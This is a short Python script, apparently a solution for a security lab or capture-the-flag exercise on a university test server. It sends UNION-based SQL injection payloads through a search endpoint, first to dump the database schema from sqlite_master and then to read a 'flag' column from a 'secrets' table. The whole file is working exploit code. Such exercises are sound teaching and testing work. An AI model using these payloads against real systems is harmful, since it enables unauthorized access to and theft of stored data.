import requests as req
import urllib.parse


def search(query):
    url = f"http://cns-test.idlab.uantwerpen.be:50010/search?q={query}"
    try:
        res = req.get(url)
        print(res.text)
    except req.exceptions.ConnectionError as e:
        print(e)


search("Widget' UNION SELECT name, sql from sqlite_master;--")
search("Widget' UNION SELECT id, flag from secrets;--")
